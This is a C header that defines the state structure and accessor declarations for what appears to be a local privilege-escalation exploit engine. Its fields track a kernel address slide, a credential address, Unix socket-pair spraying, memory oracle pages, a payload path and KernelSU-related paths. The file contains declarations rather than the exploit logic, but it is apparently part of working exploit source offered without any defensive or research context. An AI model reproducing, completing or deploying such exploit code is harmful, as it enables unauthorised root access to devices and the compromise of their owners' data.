#ifndef LSPRIVILEGE_UAR143466_ENGINE_STATE_H
#define LSPRIVILEGE_UAR143466_ENGINE_STATE_H

#include <stddef.h>
#include "profile/uar143466_config.h"

#define UAR466_NT 512U
#define UAR466_NCH 16U
#define UAR466_UDS_PAIRS 24U
#define UAR466_NWORK 32U
#define UAR466_PAGE_SIZE 4096U
#define UAR466_UDS_LEN_MAX 131072U
#define UAR466_ORACLE_CAP 16384U
#define UAR466_CALIB_TCP6 512U
#define UAR466_BASE_PORT 22000U
#define UAR466_UID_NOBODY 65534U

/* All mutable engine state lives in ExploitSession; the C engine reaches it
 * through lspriv_uar143466_state(). */
typedef struct lspriv_uar143466_state {
    int w_ctl[UAR466_NWORK][2];
    int w_fd[UAR466_NWORK];
    int uds_sv[UAR466_UDS_PAIRS][2];
    int uds_cnt[UAR466_UDS_PAIRS];
    int uds_used;
    unsigned char uds_drain[UAR466_UDS_LEN_MAX];
    size_t uds_len;
    unsigned char *g_pl;
    unsigned long g_B;
    unsigned long g_slide;
    unsigned long g_cred;
    unsigned char *g_trace_buf;
    int g_trace_cpu;
    unsigned long g_map_addr[UAR466_NT];
    unsigned long g_oracle_pages[UAR466_ORACLE_CAP];
    int g_oracle_n;
    unsigned long g_memstart;
    int g_memstart_hits;
    int g_memstart_valid;
    int g_calib_fds[UAR466_CALIB_TCP6];
    int g_calib_n;
    int *g_pool;
    int g_npool;
    int g_pi;
    unsigned long g_ctldata;
    char payload_path[256];
    char marker_path[256];
    char ksud_path[256];
    char ksu_kmi[64];
} lspriv_uar143466_engine_state;

#ifdef __cplusplus
extern "C" {
#endif

const lspriv_uar143466_config *lspriv_uar143466_cfg(void);
lspriv_uar143466_engine_state *lspriv_uar143466_state(void);
const char *lspriv_uar143466_payload_path(void);

#ifdef __cplusplus
}
#endif

#endif
